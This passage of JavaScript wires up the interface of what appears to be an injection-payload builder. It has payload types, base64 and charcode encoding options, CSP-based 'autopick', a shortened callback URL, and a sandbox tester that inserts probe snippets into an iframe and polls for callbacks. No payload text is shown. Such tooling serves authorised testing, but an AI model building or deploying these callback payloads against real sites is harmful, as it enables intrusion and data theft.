    if (tLog) tLog.textContent = '';
    setStatus(t('status_test_run', 'Running in sandbox...'), 'warn');
    startPolling();
  }

  function openTester() {
    if (!modal) return;
    modal.hidden = false;
    document.body.style.overflow = 'hidden';
    if (tProbes) {
      tProbes.innerHTML = NOJS_TYPES.map(function (item) {
        return '<button type="button" class="btn ghost small" data-probe="' + item.key + '">' + t('nojs.' + item.key, item.key) + '</button>';
      }).join('');
    }
    if (tLog) tLog.textContent = '';
    loggedIds = {};
    setTestStatus(statusRows(''));
  }

  function closeTester() {
    pollToken++;
    if (timer) clearInterval(timer);
    timer = null;
    if (modal) modal.hidden = true;
    document.body.style.overflow = '';
    if (frame) frame.srcdoc = '';
    testId = '';
  }

  function bind() {
    if (modesEl) {
      modesEl.querySelectorAll('[data-pb-mode-btn]').forEach(function (btn) {
        btn.addEventListener('click', function () {
          setMode(btn.getAttribute('data-pb-mode-btn') === 'nojs');
        });
      });
    }
    if (typesEl) {
      typesEl.querySelectorAll('[data-pb-type]').forEach(function (btn) {
        btn.addEventListener('click', function () {
          state.type = btn.getAttribute('data-pb-type');
          pressType();
          syncOpts();
          recompute();
        });
      });
    }
    if (optsEl) {
      optsEl.querySelectorAll('[data-pb-in]').forEach(function (box) {
        box.addEventListener('change', function () {
          var key = box.getAttribute('data-pb-in');
          state.opts[key] = box.checked;
          if ((key === 'b64' || key === 'charcode') && box.checked) {
            var other = key === 'b64' ? 'charcode' : 'b64';
            state.opts[other] = false;
            var otherBox = optsEl.querySelector('[data-pb-in="' + other + '"]');
            if (otherBox) otherBox.checked = false;
          }
          syncOpts();
          recompute();
        });
      });
    }
    var identEl = document.getElementById('new_identifier');
    if (identEl) identEl.addEventListener('input', recompute);
    var autopickBtn = document.getElementById('pb-autopick');
    if (autopickBtn) autopickBtn.addEventListener('click', autopick);
    var cspApply = document.getElementById('pb-csp-apply');
    if (cspApply) cspApply.addEventListener('click', function () {
      var csp = cspEl ? cspEl.value.trim() : '';
      if (!csp) { openAutopick(); return; }
      applyCspText(csp);
    });
    Array.prototype.forEach.call(document.querySelectorAll('[data-autopick-close]'), function (el) {
      el.addEventListener('click', closeAutopick);
    });
    var cspModalArea = document.getElementById('pb-csp-modal');
    if (cspModalArea) {
      var verdictTimer = null;
      cspModalArea.addEventListener('input', function () {
        clearTimeout(verdictTimer);
        verdictTimer = setTimeout(function () { renderCspVerdict(cspModalArea.value); }, 200);
      });
    }
    var autopickOpen = document.getElementById('pb-autopick-open');
    if (autopickOpen) autopickOpen.addEventListener('click', applyAutopickFromModal);
    document.addEventListener('keydown', function (ev) {
      if (ev.key === 'Escape') closeAutopick();
    });
    var tester = document.getElementById('pb-tester');
    if (tester) tester.addEventListener('click', openTester);
    var use = document.getElementById('pb-use');
    if (use) use.addEventListener('click', useInForm);
    var copy = document.getElementById('pb-copy');
    if (copy) copy.addEventListener('click', copyOutput);
    var run = document.getElementById('tester-run');
    if (run) run.addEventListener('click', loadSnippet);
    var all = document.getElementById('tester-all');
    if (all) all.addEventListener('click', runAllProbes);
    var reset = document.getElementById('tester-reset');
    if (reset) reset.addEventListener('click', function () {
      pollToken++;
      if (timer) clearInterval(timer);
      timer = null;
      if (frame) frame.srcdoc = '';
      if (tLog) tLog.textContent = '';
      loggedIds = {};
      testId = '';
      setTestStatus(statusRows(''));
      if (tStatus) tStatus.innerHTML = statusRows('');
    });
    Array.prototype.forEach.call(document.querySelectorAll('[data-tester-close]'), function (el) {
      el.addEventListener('click', closeTester);
    });
    if (tProbes) {
      tProbes.querySelectorAll('[data-probe]').forEach(function (btn) {
        btn.addEventListener('click', function () {
          if (!frame || !frame.contentDocument) return;
          var key = btn.getAttribute('data-probe');
          var base = state.opts.shortboost && canBoostNow() ? shortboostUrl(cbBase) : cbBase;
          if (!testId) testId = randomId();
          var snip = buildNojsSnippet(key, state.opts, base, testId)
            .replace(/{{SLUG}}/g, cfg.slug || 'racoon');
          try { frame.contentDocument.body.insertAdjacentHTML('beforeend', snip); } catch (e) { }
          setTimeout(function () { triggerNojsInteraction(frame.contentDocument, key); }, 350);
          startPolling();
        });
      });
    }
  }

  buildModes();
  buildTypes();
  buildOpts();
  (function () {
    var sbInit = document.querySelector('[data-pb-in="shortboost"]');
    if (sbInit) sbInit.checked = !!state.opts.shortboost;
  })();
  bind();
  setMode(false, 'script');
})();